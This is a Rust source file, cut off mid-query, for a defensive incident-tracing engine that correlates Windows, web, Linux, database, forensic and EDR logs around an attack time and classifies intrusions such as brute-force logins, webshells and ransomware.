//! 溯源引擎 M1：时间窗裁剪 → 跨批次证据抓取（windows + middleware）→ 规则打标 + 统计聚合
//! → T1~T4 定性与置信度。定性核心为纯函数（classify_*，可单测）；L1~L4/T5/T6 与 LLM 深度研判为 M3。
//! 误报抑制：取证工具白名单（MXAT 经验）在证据入口统一过滤。
//! E1：gather 阶段同步收集打标流（TagHit），收尾在流上评估阈值/序列组合规则（composite.rs）。

use anyhow::Result;
use serde_json::json;
use std::collections::{BTreeMap, HashSet};
use std::path::PathBuf;

use crate::services::detect_rules;
use crate::services::trace::composite::{self, TagHit};

/// 打标流收集上限（每模块；4625 洪水等极端规模下截断保护）
const TAG_STREAM_CAP: usize = 50000;

/// 取证/运维白名单：命中则不计为攻击证据（MXAT 经验：Get-Logs-Tool/Autoruns/WinLog_GUI/Everything 等）
const FORENSIC_WHITELIST: &str =
    r"(?i)get-logs-tool|autoruns|winlog_gui|everything64?\.exe|procexp\d*\.exe|hollows_hunter";

pub struct TraceQuery {
    /// None=全部模块；"windows"/"middleware"（M1 范围）
    pub module: Option<String>,
    /// 指定单批次 ID（跨模块目录查找）
    pub batch_id: Option<String>,
    /// 攻击时间锚点（unix 秒）
    pub attack_time: i64,
    /// 时间窗（小时，默认 12，对齐 MXAT ±12h）
    pub window_hours: i64,
}

#[derive(Clone)]
struct Ev {
    time: i64,
    module: &'static str,
    batch: String,
    batch_name: String,
    severity: &'static str,
    rule: String,
    rule_title: String,
    /// ATT&CK 战术（Kill-Chain 时间线分组用，空=未标注）
    kill_chain: &'static str,
    actor: String,
    text: String,
    /// 证据来源标识（Provider/采集类别/parser 等）——EVD-09：取证工具白名单只作用于
    /// 该字段（工具自身产物），不再对日志全文子串匹配（命令行里带 procexp64.exe 即可抑制自身证据）
    origin: String,
    row_id: Option<i64>,
}

#[derive(Default, Clone)]
struct IpFail {
    count: u64,
    first: i64,
    last: i64,
}

#[derive(Default)]
struct WinSignals {
    fail_by_ip: BTreeMap<String, IpFail>,
    ok_rdp_by_ip: BTreeMap<String, i64>,
    ok_type3_by_ip: BTreeMap<String, i64>,
    admin_share_ips: HashSet<String>,
    mssql_fail_by_ip: BTreeMap<String, u64>,
    mssql_danger: Vec<Ev>,
    svc7045: Vec<Ev>,
    host_exec_ips: HashSet<String>,
    proc4688_susp: Vec<Ev>,
    terminal_rdp: Vec<Ev>,
    /// 勒索信计数（Windows 批次 snapshots/win_ransom.jsonl 非空行 + Linux RansomNote 事件）
    ransom_note_count: u64,
    /// attack_type=T5 规则命中（勒索母体/删卷影）
    ransom_rule_hits: Vec<Ev>,
    /// 远控服务命中（T6 链条佐证）
    rat_hits: Vec<Ev>,
    /// 可疑下载（浏览器 Download 事件中的可执行/脚本附件，银狐投递特征）
    download_susp: Vec<Ev>,
    // ---- E7 证据覆盖探针（廉价 COUNT，缺口提示用）----
    n_4688: u64,
    n_5145: u64,
    n_mssql: u64,
    n_download: u64,
}

#[derive(Default)]
struct LinuxSignals {
    ssh_fail_by_ip: BTreeMap<String, IpFail>,
    ssh_ok_by_ip: BTreeMap<String, i64>,
    /// root 直接登录成功的来源 IP（L1 加分）
    root_login_ips: HashSet<String>,
    /// Webshell 检出（L2；亦为 T4 加分）
    webshell_hits: Vec<Ev>,
    /// 矿池/挖矿外联特征（L4）
    mining_hits: Vec<Ev>,
    /// 持久化命中：公钥后门/可疑 cron/systemd/账户变更（L3）
    persist_hits: Vec<Ev>,
    /// 勒索信事件行（RansomNote source，T5）
    ransom_notes: Vec<Ev>,
    // ---- E7 证据覆盖探针 ----
    n_web_files: u64,
    n_persist: u64,
    n_netstat: u64,
}

#[derive(Default)]
struct MwSignals {
    attack_by_ip: BTreeMap<String, u64>,
    webshell_hits: Vec<Ev>,
    upload_hits: u64,
    scan_rows: u64,
    /// 每条规则的命中计数（标题, 次数），按次数降序，供 T4 理由与时间线展示
    rule_hits: Vec<(String, u64)>,
    // ---- 利用成功信号（攻击特征行返回 2xx，区别于「仅探测被 4xx 拒绝」）----
    success_hits: u64,
    /// 命中行含严重/高危级规则（RCE/Webshell/注入类）→ 强加分
    success_critical: bool,
    success_first: i64,
    /// 展示用样例（≤2 条）
    success_examples: Vec<String>,
}

/// D2：数据库侧信号（mysql_general/mysql_error/postgresql/redis 事件打标后聚合）
#[derive(Default)]
struct DbSignals {
    /// 数据库攻击语句/命令（d-* 规则命中）按主体计数——画像与 T4 跨源关联用
    attack_by_ip: BTreeMap<String, u64>,
    /// 注入语句命中（d-sqli-statement）样例（T4 加分与理由）
    sqli_hits: Vec<Ev>,
    /// 认证失败（弱口令爆破）按 IP 聚合
    fail_by_ip: BTreeMap<String, IpFail>,
    /// 每条规则命中计数（标题, 次数），按次数降序
    rule_hits: Vec<(String, u64)>,
}

/// Q6：主机取证侧信号（plaso 时间线打标后聚合——T5 勒索落地证据 + 执行/持久化痕迹）
#[derive(Default)]
struct FsSignals {
    /// 勒索文件/信落地（f-ransom-file，attack_type=T5 → T5 定性加分）
    ransom_hits: Vec<Ev>,
    /// 执行/持久化痕迹（f-exec/f-persist）样例
    exec_persist_hits: Vec<Ev>,
    /// 每条规则命中计数
    rule_hits: Vec<(String, u64)>,
}

/// E6：EDR 行为库信号（第六证据源）——事件日志缺位时的终端行为面
#[derive(Default)]
struct EdrSignals {
    /// 用户可写目录进程的外网外联（高价值：伪装落地马 C2 心跳画像锚点）
    suspicious: Vec<Ev>,
}

/// 用户可写目录（与 edr::analysis 同口径的通用判据）
fn user_writable_path(path_lower: &str) -> bool {
    if ["/tmp/", "/var/tmp/", "/dev/shm/", "/home/", "/root/"].iter().any(|p|path_lower.starts_with(p)) { return true; }
    ["\\appdata\\", "/appdata/", "\\users\\public", "/users/public", "\\temp\\", "/temp/", "\\programdata\\", "/programdata/", "\\downloads\\", "/downloads/"]
        .iter()
        .any(|m| path_lower.contains(m))
}

/// 「先败后成」理由里的成功登录时刻：不大于 0 是无有效时间，不得渲染成 01-01 00:00:00
fn ok_time_text(ts: i64) -> String {
    if ts <= 0 {
        return crate::services::UNKNOWN_TIME_TEXT.to_string();
    }
    chrono::DateTime::from_timestamp(ts, 0)
        .map(|d| d.format("%m-%d %H:%M:%S").to_string())
        .unwrap_or_else(|| crate::services::UNKNOWN_TIME_TEXT.to_string())
}

/// 简易外网判定：非私网/环网/链路本地即视为外网（定性加分项用，不追求精确）。
/// TRC-01：IPv4 走 Ipv4Addr 解析——filter_map 收集后直接索引会在 FQDN/user@host 等非 IP 形态上越界 panic
pub fn is_external_ip(ip: &str) -> bool {
    let ip = ip.trim();
    if ip.is_empty() || ip == "-" {
        return false;
    }
    if ip.contains(':') {
        let lower = ip.to_ascii_lowercase();
        return !(lower.starts_with("fe80:") || lower.starts_with("fc") || lower.starts_with("fd")
            || lower == "::1" || lower.starts_with("::ffff:10.") || lower.starts_with("::ffff:192.168."));
    }
    let Ok(v) = ip.parse::<std::net::Ipv4Addr>() else {
        return false; // 非 IPv4（FQDN/主机名等）一律不算外网
    };
    let o = v.octets();
    match (o[0], o[1]) {
        (10, _) | (127, _) | (0, _) => false,
        (172, b) if (16..=31).contains(&b) => false,
        (192, 168) => false,
        (169, 254) => false,
        _ => true,
    }
}

fn whitelisted(text: &str) -> bool {
    detect_rules_regex().is_match(text)
}

fn detect_rules_regex() -> &'static regex::Regex {
    static RE: std::sync::OnceLock<regex::Regex> = std::sync::OnceLock::new();
    RE.get_or_init(|| regex::Regex::new(FORENSIC_WHITELIST).expect("白名单正则"))
}

pub struct TraceBatch<'a> {
    pub sub: &'a str,
    pub id: &'a str,
    pub name: &'a str,
    pub dir: &'a std::path::Path,
    pub connection: &'a rusqlite::Connection,
}

enum ScanConnection<'a> {
    Classic(rusqlite::Connection),
    Explicit(&'a rusqlite::Connection),
}

impl std::ops::Deref for ScanConnection<'_> {
    type Target = rusqlite::Connection;

    fn deref(&self) -> &Self::Target {
        match self {
            Self::Classic(conn) => conn,
            Self::Explicit(conn) => conn,
        }
    }
}

fn scan_connection<'a>(
    input: Option<&[TraceBatch<'a>]>,
    sub: &str,
    id: &str,
    open_classic: impl FnOnce() -> Result<rusqlite::Connection>,
) -> Result<ScanConnection<'a>> {
    match input {
        Some(input) => input.iter().find(|batch| batch.sub == sub && batch.id == id)
            .map(|batch| ScanConnection::Explicit(batch.connection))
            .ok_or_else(|| anyhow::anyhow!("缺少指定批次")),
        None => open_classic().map(ScanConnection::Classic),
    }
}

/// 批次清单：(id, 展示名)。显式证据输入只允许访问调用方提供的批次。
fn batches(sub: &str, batch_id: &Option<String>, input: Option<&[TraceBatch<'_>]>) -> Vec<(String, String, PathBuf)> {
    if let Some(input) = input {
        return input.iter().filter(|batch| sub == batch.sub && batch_id.as_deref().is_none_or(|id| id == batch.id))
            .map(|batch| (batch.id.to_owned(), batch.name.to_owned(), batch.dir.to_owned()))
            .collect();
    }
    let root = crate::data_dir().join(sub);
    let mut out = Vec::new();
    let Ok(entries) = std::fs::read_dir(&root) else {
        return out;
    };
    for e in entries.filter_map(|e| e.ok()) {
        let dir = e.path();
        if !dir.is_dir() {
            continue;
        }
        let id = e.file_name().to_string_lossy().into_owned();
        if let Some(want) = batch_id {
            if &id != want {
                continue;
            }
        }
        let name = std::fs::read(dir.join("meta.json"))
            .ok()
            .and_then(|b| serde_json::from_slice::<serde_json::Value>(&b).ok())
            .and_then(|m| m["name"].as_str().map(String::from))
            .unwrap_or_else(|| id.clone());
        out.push((id, name, dir));
    }
    out
}

/// EVD-09：白名单只匹配证据的来源标识（工具自身产物），不匹配日志原文；
/// 被抑制条目计入 *filtered（返回体呈现，保证「静默丢证据」可见）
fn push_ev(filtered: &mut u64, out: &mut Vec<Ev>, ev: Ev) {
    if ev.origin.is_empty() || !whitelisted(&ev.origin) {
        out.push(ev);
    } else {
        *filtered += 1;
    }
}

const EVIDENCE_CAP: usize = 400;

/// 溯源主入口（本地引擎，无 LLM；M3 再叠加 LLM 深度研判）
pub fn analyze(q: &TraceQuery) -> Result<serde_json::Value> {
    analyze_inner(q, false, None)
}

pub(crate) fn analyze_exact_batch(q: &TraceQuery) -> Result<serde_json::Value> {
    anyhow::ensure!(q.module.is_some() && q.batch_id.is_some(), "缺少批次范围");
    analyze_inner(q, true, None)
}

pub(crate) fn analyze_batch_from(q: &TraceQuery, input: &TraceBatch<'_>) -> Result<serde_json::Value> {
    analyze_inner(q, true, Some(std::slice::from_ref(input)))
}

/// Run the classic local analyzer over only the authorized, caller-supplied evidence connections.
pub fn analyze_scoped(q: &TraceQuery, inputs: &[TraceBatch<'_>], config: Option<&std::path::Path>) -> Result<serde_json::Value> {
    use crate::services::trace::rules;
    use sha2::{Digest, Sha256};
    anyhow::ensure!(inputs.len() <= 40, "超出溯源批次范围");
    anyhow::ensure!((1..=4_102_444_800).contains(&q.attack_time), "无效的溯源时间");
    let enabled = rules::governance_snapshot(config)?;
    let digest = format!("{:x}", Sha256::digest(serde_json::to_vec(&enabled)?));
    let mut result = detect_rules::with_scoped_rules(&enabled, || {
        rules::with_scoped_rules(enabled.clone(), || analyze_inner(q, false, Some(inputs)))
    })?;
    result["ruleSha256"] = json!(digest);
    result["ruleVersion"] = json!(format!("trace-v1-{digest}"));
    Ok(result)
}

fn analyze_inner(q: &TraceQuery, exact_batch: bool, input: Option<&[TraceBatch<'_>]>) -> Result<serde_json::Value> {
    let hours = if q.window_hours <= 0 { 12 } else { q.window_hours.min(72) };
    let span = hours * 3600;
    let (t0, t1) = (q.attack_time - span, q.attack_time + span);
    let want_windows = q.module.as_deref().map(|m| m == "windows").unwrap_or(true);
    let want_mw = q.module.as_deref().map(|m| m == "middleware").unwrap_or(true);
    let want_linux = q.module.as_deref().map(|m| m == "linux").unwrap_or(true);

    let mut win = WinSignals::default();
    let mut mw = MwSignals::default();
    let mut lx = LinuxSignals::default();
    let mut db = DbSignals::default();
    let mut evidence: Vec<Ev> = Vec::new();
    // E1 打标流（每模块；组合规则判定输入）
    let mut tags_win: Vec<TagHit> = Vec::new();
    let mut tags_mw: Vec<TagHit> = Vec::new();
    let mut tags_lx: Vec<TagHit> = Vec::new();
    let mut tags_db: Vec<TagHit> = Vec::new();
    let mut fs = FsSignals::default();
    let (mut n_win, mut n_mw, mut n_linux, mut n_db, mut n_fs) = (0u64, 0u64, 0u64, 0u64, 0u64);
    // EVD-08/09：证据抓取触顶截断的来源清单 + 白名单抑制计数（都不再静默）
    let mut trunc: Vec<&'static str> = Vec::new();
    let mut filtered: u64 = 0;

    if want_windows {
        for (id, name, dir) in batches("windows", &q.batch_id, input) {
            let Ok(conn) = scan_connection(input, "windows", &id, || Ok(crate::services::windows::db::open_readonly(&dir)?)) else {
                continue;
            };
            n_win += 1;
            let anchor = batch_snapshot_anchor(&dir);
            gather_windows(&conn, &id, &name, t0, t1, anchor, &mut win, &mut evidence, &mut tags_win, &mut filtered, &mut trunc);
            // Windows 勒索信工件（TLSC 批次 snapshots/win_ransom.jsonl，非空行即一封）
            if let Ok(content) = std::fs::read_to_string(dir.join("snapshots").join("win_ransom.jsonl")) {
                win.ransom_note_count += content.lines().filter(|l| !l.trim().is_empty()).count() as u64;
            }
        }
    }
    if want_mw {
        for (id, name, dir) in batches("web", &q.batch_id, input) {
            let Ok(conn) = scan_connection(input, "web", &id, || Ok(crate::services::middleware::db::open_readonly(&dir)?)) else {
                continue;
            };
            n_mw += 1;
            gather_middleware(&conn, &id, &name, t0, t1, &mut mw, &mut evidence, &mut tags_mw, &mut filtered, &mut trunc);
        }
    }
    if want_linux {
        for (id, name, dir) in batches("linux", &q.batch_id, input) {
            let Ok(conn) = scan_connection(input, "linux", &id, || Ok(crate::services::linux::db::open_readonly(&dir)?)) else {
                continue;
            };
            n_linux += 1;
            let anchor = batch_snapshot_anchor(&dir);
            gather_linux(&conn, &id, &name, t0, t1, anchor, &mut lx, &mut evidence, &mut tags_lx, &mut filtered, &mut trunc);
        }
    }
    // D2：数据库批次作为第四证据源（与 windows/linux/middleware 同口径：batch_id 即单批次模式，
    // 跨模块跨源需「全部批次」或同批次 ID —— 合成测试用同 ID 约定）
    for (id, name, dir) in (!exact_batch || q.module.as_deref() == Some("database"))
        .then(|| batches("db", &q.batch_id, input)).into_iter().flatten() {
        let Ok(conn) = scan_connection(input, "db", &id, || Ok(crate::services::database::db::open_readonly(&dir)?)) else {
            continue;
        };
        n_db += 1;
        gather_database(&conn, &id, &name, t0, t1, &mut db, &mut evidence, &mut tags_db, &mut filtered, &mut trunc);
    }
    // Q6：主机取证批次作为第五证据源（与 db 同口径：无条件收集、batch_id 过滤限定；
    // plaso 时间线 → T5 勒索落地证据 + 执行/持久化痕迹）
    for (id, name, dir) in (!exact_batch || q.module.as_deref() == Some("forensics"))
        .then(|| batches("forensics", &q.batch_id, input)).into_iter().flatten() {
        let Ok(conn) = scan_connection(input, "forensics", &id, || Ok(crate::services::forensics::db::open_readonly(&dir)?)) else {
            continue;
        };
        n_fs += 1;
        gather_forensics(&conn, &id, &name, t0, t1, &mut fs, &mut evidence, &mut filtered, &mut trunc);
    }
    // E6：EDR 行为批次作为第六证据源（同口径：无条件收集、batch_id 过滤限定；
    // 事件日志缺位时的终端行为面——用户目录进程外网外联 → 画像锚点 + T4 加分）
    let mut edr = EdrSignals::default();
    let mut n_edr: u64 = 0;
    for (id, name, dir) in (!exact_batch || q.module.as_deref() == Some("edr"))
        .then(|| batches("edr", &q.batch_id, input)).into_iter().flatten() {
        let Ok(conn) = scan_connection(input, "edr", &id, || crate::services::edr::query::open_readonly(&dir)) else {
            continue;
        };
        n_edr += 1;
        gather_edr(&conn, &id, &name, t0, t1, input.is_some(), &mut edr, &mut evidence, &mut filtered, &mut trunc);
    }
    win.ransom_note_count += lx.ransom_notes.len() as u64;

    // 定性（纯函数）
    let mut types = Vec::new();
    if let Some(v) = classify_t1(&win) {
        types.push(v);
    }
    if let Some(v) = classify_t2(&win) {
        types.push(v);
    }
    if let Some(v) = classify_t3(&win) {
        types.push(v);
    }
    if let Some(v) = classify_t4(&mw, &win, &lx, &db) {
        types.push(v);
    }
    if let Some(v) = classify_t5(&win, &lx, &fs) {
        types.push(v);
    }
    if let Some(v) = classify_t6(&win) {
        types.push(v);
    }
    for v in [classify_l1(&lx), classify_l2(&lx), classify_l3(&lx), classify_l4(&lx)].into_iter().flatten() {
        types.push(v);
    }
    // E6：EDR 用户目录进程外网外联 → T4 画像加分（无 T4 条目时不另立定性，证据与画像已先行）
    boost_t4_with_edr(&mut types, &edr);

    // E1：组合规则（阈值/序列）在打标流上评估——attack_type 命中既有定性则加分，否则输出独立定性条目
    eval_composite(&tags_win, "windows", &mut types, &mut evidence, &mut filtered);
    eval_composite(&tags_mw, "middleware", &mut types, &mut evidence, &mut filtered);
    eval_composite(&tags_lx, "linux", &mut types, &mut evidence, &mut filtered);
    eval_composite(&tags_db, "database", &mut types, &mut evidence, &mut filtered);

    // 攻击者画像：证据按主体聚合；证据明细按时间升序（时间线口径）
    evidence.sort_by_key(|e| e.time);
    let mut actors: BTreeMap<String, serde_json::Value> = BTreeMap::new();
    for ev in &evidence {
        if ev.actor.is_empty() {
            continue;
        }
        let a = actors
            .entry(ev.actor.clone())
            .or_insert_with(|| json!({ "actor": ev.actor, "firstSeen": ev.time, "hits": 0, "external": is_external_ip(&ev.actor) }));
        a["hits"] = json!(a["hits"].as_u64().unwrap_or(0) + 1);
        if ev.time < a["firstSeen"].as_i64().unwrap_or(i64::MAX) {
            a["firstSeen"] = json!(ev.time);
        }
    }

    let evidence_total = evidence.len();
    // 先保留高严重度与靠近锚点的证据，再按时间呈现，防最早噪声挤走后段关键事实。
    evidence.sort_by_key(|e| (std::cmp::Reverse(match e.severity { "严重" | "critical" => 3, "高危" | "high" => 2, "中危" | "medium" => 1, _ => 0 }), e.time.abs_diff(q.attack_time)));
    evidence.truncate(EVIDENCE_CAP);
    evidence.sort_by_key(|e| e.time);
    Ok(json!({
        "window": [t0, t1],
        "attackTime": q.attack_time,
        "windowHours": hours,
        "scanned": { "windows": n_win, "middleware": n_mw, "linux": n_linux, "database": n_db, "forensics": n_fs, "edr": n_edr },
        // EVD-08/09：截断与抑制显式呈现——噪声灌满窗口时后段攻击行可能被 LIMIT 切掉，
        // 此处列出触顶来源；filteredWhiteListed=被取证工具白名单抑制的证据条数
        "evidenceTruncated": trunc,
        "evidenceTotal": evidence_total,
        "evidenceShown": evidence.len(),
        "filteredWhitelisted": filtered,
        "coverage": {
            "login_audit": !win.fail_by_ip.is_empty() || !win.ok_rdp_by_ip.is_empty() || !win.ok_type3_by_ip.is_empty(),
            "terminal_rdp": !win.terminal_rdp.is_empty(),
            "has_4688": win.n_4688 > 0,
            "has_5145": win.n_5145 > 0,
            "mssql_log": win.n_mssql > 0,
            "browser_download": win.n_download > 0,
            "middleware_log": n_mw > 0,
            "linux_web": lx.n_web_files > 0,
            "ssh_log": !lx.ssh_fail_by_ip.is_empty() || !lx.ssh_ok_by_ip.is_empty(),
            "ln_persist": lx.n_persist > 0,
            "netstat": lx.n_netstat > 0,
            "ransom": win.ransom_note_count > 0 || !lx.ransom_notes.is_empty(),
            "database_log": n_db > 0,
            "forensics_timeline": n_fs > 0,
            "edr_log": n_edr > 0,
        },
        "types": types,
        "actors": actors.values().collect::<Vec<_>>(),
        "evidence": evidence.iter().take(EVIDENCE_CAP).map(|e| {
            let mut item = json!({
                "time": e.time, "module": e.module, "batch": e.batch, "batchName": e.batch_name,
                "severity": e.severity, "rule": e.rule, "ruleTitle": e.rule_title, "killChain": e.kill_chain,
                "actor": e.actor, "text": e.text,
            });
            if let Some(inputs) = input {
                if let Some(id) = e.row_id {
                    item["rowId"] = json!(id.to_string());
                    if e.module == "edr" {
                        if let Some(source) = inputs.iter().find(|batch| batch.sub == "edr" && batch.id == e.batch) {
                            let table = source.connection.query_row(
                                "SELECT name FROM sqlite_master WHERE type='table' AND name='net_connect_operator' COLLATE NOCASE",
                                [], |row| row.get::<_, String>(0));
                            if let Ok(table) = table {
                                item["rowTable"] = json!(table);
                            }
                        }
                    }
                }
            }
            item
        }).collect::<Vec<_>>(),
        "generatedAt": chrono::Local::now().format("%Y-%m-%d %H:%M:%S").to_string(),
    }))
}

type WinConn = rusqlite::Connection;

/// E1 组合规则评估：独立纯函数入口（analyze 收尾调用）
fn eval_composite(stream: &[TagHit], module: &'static str, types: &mut Vec<serde_json::Value>, evidence: &mut Vec<Ev>, filtered: &mut u64) {
    if stream.is_empty() {
        return;
    }
    for cr in composite::load_composite_rules(module) {
        let Some(hit) = composite::eval(&cr, stream) else {
            continue;
        };
        let sev: &'static str = match cr.severity.as_str() {
            "严重" => "严重",
            "高危" => "高危",
            "低危" => "低危",
            _ => "中危",
        };
        let top_actor = hit.actors.first().map(|(a, _)| a.clone()).unwrap_or_default();
        // 参与既有定性置信度加分（attack_type 指向已有条目时不另立条目）
        if !cr.attack_type.is_empty() {
            let mut merged = false;
            for t in types.iter_mut() {
                if t["id"].as_str() == Some(cr.attack_type.as_str()) {
                    let score = t["score"].as_i64().unwrap_or(0) + 1;
                    t["score"] = json!(score);
                    if let Some(arr) = t["reasons"].as_array_mut() {
                        arr.push(json!(format!("关联规则「{}」命中：{}", cr.title, hit.reason)));
                    }
                    merged = true;
                    break;
                }
            }
            if merged {
                push_ev(filtered, evidence, Ev {
                    time: hit.first, module, batch: String::new(), batch_name: String::new(),
                    severity: sev, rule: cr.name.clone(), rule_title: cr.title.clone(), kill_chain: "",
                    actor: top_actor.clone(), text: format!("[关联规则·支撑{}] {}", cr.attack_type, hit.reason),
                    origin: String::new(), row_id: None,
                });
                continue;
            }
        }
        let actors = hit
            .actors
            .iter()
            .take(10)
            .map(|(a, c)| json!({ "actor": a, "external": is_external_ip(a), "hits": c }))
            .collect::<Vec<_>>();
        push_ev(filtered, evidence, Ev {
            time: hit.first, module, batch: String::new(), batch_name: String::new(),
            severity: sev, rule: cr.name.clone(), rule_title: cr.title.clone(), kill_chain: "",
            actor: top_actor, text: hit.reason.clone(),
            origin: String::new(), row_id: None,
        });
        types.push(json!({
            "id": cr.name, "name": cr.title, "confidence": composite::confidence_of(&cr), "score": 1,
            "actors": actors, "reasons": [hit.reason], "firstSeen": hit.first, "composite": true,
        }));
    }
}

/// 批次快照锚点（Linux 与 Windows 共用）：优先取采集清单完成时刻，依次回退批次末条有效时间、上传时间；皆无则 0
fn batch_snapshot_anchor(dir: &std::path::Path) -> i64 {
    let meta = std::fs::read(dir.join("meta.json"))
        .ok()
        .and_then(|b| serde_json::from_slice::<serde_json::Value>(&b).ok());
    crate::services::tlsc::manifest_of(dir)
        .and_then(|m| {
            m.pointer("/run/finished")
                .and_then(serde_json::Value::as_str)
                .and_then(|s| chrono::DateTime::parse_from_rfc3339(s).ok())
                .map(|t| t.timestamp())
        })
        .or_else(|| meta.as_ref().and_then(|m| m["timeRange"][1].as_i64()).filter(|t| *t > 0))
        .or_else(|| {
            use chrono::TimeZone;
            meta.as_ref()
                .and_then(|m| m["uploadedAt"].as_str())
                .and_then(|s| chrono::NaiveDateTime::parse_from_str(s, "%Y-%m-%d %H:%M:%S").ok())
                .and_then(|t| chrono::Local.from_local_datetime(&t).earliest())
                .map(|t| t.timestamp())
        })
        .unwrap_or(0)
}

#[allow(clippy::too_many_arguments)]
fn gather_windows(
    conn: &WinConn,
    batch: &str,
    batch_name: &str,
    t0: i64,
    t1: i64,
    snapshot_anchor: i64,
    s: &mut WinSignals,
    evidence: &mut Vec<Ev>,
    tags: &mut Vec<TagHit>,
    filtered: &mut u64,
    trunc: &mut Vec<&'static str>,
) {
    // E1：登录/账户类事件打标流（4625/4624 等行级数据不进证据，仅 TagHit 供组合规则判定）
    if tags.len() < TAG_STREAM_CAP {
        if let Ok(mut stmt) = conn.prepare(
            "SELECT time, event_id, ip, user FROM windows_event
             WHERE event_id IN (4624,4625,4672,4720,4724,4726,4740) AND time BETWEEN ?1 AND ?2
             ORDER BY time ASC LIMIT ?3",
        ) {
            let rows: Vec<(i64, Option<i64>, Option<String>, Option<String>)> = stmt
                .query_map(rusqlite::params![t0, t1, TAG_STREAM_CAP - tags.len()], |r| {
                    Ok((r.get(0)?, r.get(1)?, r.get(2)?, r.get(3)?))
                })
                .map(|it| it.filter_map(Result::ok).collect())
                .unwrap_or_default();
            for (time, eid, ip, user) in rows {
                let actor = ip.filter(|s| !s.is_empty()).or(user).unwrap_or_default();
                for r in detect_rules::tag_windows(eid, "") {
                    tags.push(TagHit { time, actor: actor.clone(), rule: r.id.to_string(), text: String::new() });
                }
            }
        }
    }

    // E7 证据覆盖探针（一次 COUNT 多值）
    if let Ok(mut stmt) = conn.prepare(
        "SELECT SUM(event_id=4688), SUM(event_id=5145),
                SUM(provider LIKE '%MSSQL%'), SUM(provider LIKE '%Download%')
         FROM windows_event WHERE time BETWEEN ?1 AND ?2",
    ) {
        if let Ok((a, b, c, d)) = stmt.query_row([t0, t1], |r| {
            Ok((r.get::<_, Option<i64>>(0)?, r.get::<_, Option<i64>>(1)?,
                r.get::<_, Option<i64>>(2)?, r.get::<_, Option<i64>>(3)?))
        }) {
            s.n_4688 = a.unwrap_or(0) as u64;
            s.n_5145 = b.unwrap_or(0) as u64;
            s.n_mssql = c.unwrap_or(0) as u64;
            s.n_download = d.unwrap_or(0) as u64;
        }
    }

    // 聚合查询统一急切收集（query_map 为惰性迭代器，直接丢弃不会执行）
    // 4625 失败聚合
    if let Ok(mut stmt) = conn.prepare(
        "SELECT ip, COUNT(*), MIN(time), MAX(time) FROM windows_event
         WHERE event_id=4625 AND time BETWEEN ?1 AND ?2 AND ip IS NOT NULL AND ip != '' GROUP BY ip",
    ) {
        let rows: Vec<(String, u64, i64, i64)> = stmt
            .query_map([t0, t1], |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?, r.get(3)?)))
            .map(|it| it.filter_map(Result::ok).collect())
            .unwrap_or_default();
        for (ip, count, first, last) in rows {
            s.fail_by_ip.insert(ip, IpFail { count, first, last });
        }
    }
    // 4624 成功：RDP 类型 10/7 与网络类型 3
    for (sql, map) in [
        ("SELECT ip, MIN(time) FROM windows_event WHERE event_id=4624 AND login_type IN (10,7) AND time BETWEEN ?1 AND ?2 AND ip != '' GROUP BY ip", &mut s.ok_rdp_by_ip),
        ("SELECT ip, MIN(time) FROM windows_event WHERE event_id=4624 AND login_type=3 AND time BETWEEN ?1 AND ?2 AND ip != '' GROUP BY ip", &mut s.ok_type3_by_ip),
    ] {
        if let Ok(mut stmt) = conn.prepare(sql) {
            let rows: Vec<(String, i64)> = stmt
                .query_map([t0, t1], |r| Ok((r.get(0)?, r.get(1)?)))
                .map(|it| it.filter_map(Result::ok).collect())
                .unwrap_or_default();
            for (ip, t) in rows {
                map.insert(ip, t);
            }
        }
    }
    // ADMIN$ 共享访问 IP（T3 佐证）
    if let Ok(mut stmt) = conn.prepare(
        "SELECT DISTINCT ip FROM windows_event
         WHERE (summary LIKE '%ADMIN$%' OR data_json LIKE '%ADMIN$%') AND time BETWEEN ?1 AND ?2 AND ip != ''",
    ) {
        let ips: Vec<String> = stmt
            .query_map([t0, t1], |r| r.get(0))
            .map(|it| it.filter_map(Result::ok).collect())
            .unwrap_or_default();
        for ip in ips {
            s.admin_share_ips.insert(ip);
        }
    }
    // MSSQL 失败/高危
    if let Ok(mut stmt) = conn.prepare(
        "SELECT ip, COUNT(*) FROM windows_event
         WHERE provider LIKE '%MSSQL%' AND (summary LIKE '%fail%' OR summary LIKE '%失败%')
           AND time BETWEEN ?1 AND ?2 GROUP BY ip",
    ) {
        let rows: Vec<(String, u64)> = stmt
            .query_map([t0, t1], |r| Ok((r.get(0)?, r.get(1)?)))
            .map(|it| it.filter_map(Result::ok).collect())
            .unwrap_or_default();
        for (ip, c) in rows {
            *s.mssql_fail_by_ip.entry(ip).or_insert(0) += c;
        }
    }
    // 行级：7045 / 4688 可疑 / MSSQL ⚠ / RDP 辅助事件 —— 统一走规则表打标
    // EVD-08：LIMIT 20001 探测触顶（噪声灌满窗口时后段攻击行会被切掉，触顶显式上报）
    // 用同批次登录会话 ID 关联真实来源 IP，不能把 SubjectUserName 当成 IP 做跨源匹配。
    let mut logon_ips: BTreeMap<String, Vec<(i64, String)>> = BTreeMap::new();
    if let Ok(mut stmt) = conn.prepare("SELECT time,ip,data_json FROM windows_event WHERE event_id=4624 AND time BETWEEN ?1 AND ?2 AND ip IS NOT NULL ORDER BY time") {
        if let Ok(rows) = stmt.query_map([t0.saturating_sub(86400),t1], |r|Ok((r.get::<_,i64>(0)?,r.get::<_,String>(1)?,r.get::<_,String>(2)?))) {
            for (time,ip,data) in rows.flatten() {
                if ip.parse::<std::net::IpAddr>().is_err() { continue; }
                if let Ok(v) = serde_json::from_str::<serde_json::Value>(&data) {
                    if let Some(id) = v["TargetLogonId"].as_str().filter(|id| !["0x0","0x3e7","0x3e4","0x3e5"].contains(&id.to_ascii_lowercase().as_str())) {
                        logon_ips.entry(id.to_ascii_lowercase()).or_default().push((time,ip));
                    }
                }
            }
        }
    }
    // TLSC-03：与 gather_linux 同口径——无时间采集行（如 WMI 订阅 / 隐藏账户 / 自启动 / 控制台历史）
    // 按批次快照锚点落入时间窗并追加「不代表行为发生时刻」标注，避免带 ⚠ 线索被时间窗静默排除
    let row_sql = "SELECT COALESCE(NULLIF(time,0),?3), event_id, ip, user,
            CASE WHEN time=0 THEN COALESCE(summary,'') || ' [无事件时间；按批次锚点展示，不代表行为发生时刻]' ELSE summary END,
            provider, data_json, rowid FROM windows_event
         WHERE (event_id IN (7045,4688,1102,1149,1024,1025,21,24,40)
                OR summary LIKE '%⚠%'
                OR provider IN ('Autorun','UserCheck','ConsoleHost')
                OR provider LIKE '%MSSQL%'
                OR provider LIKE '%Download%')
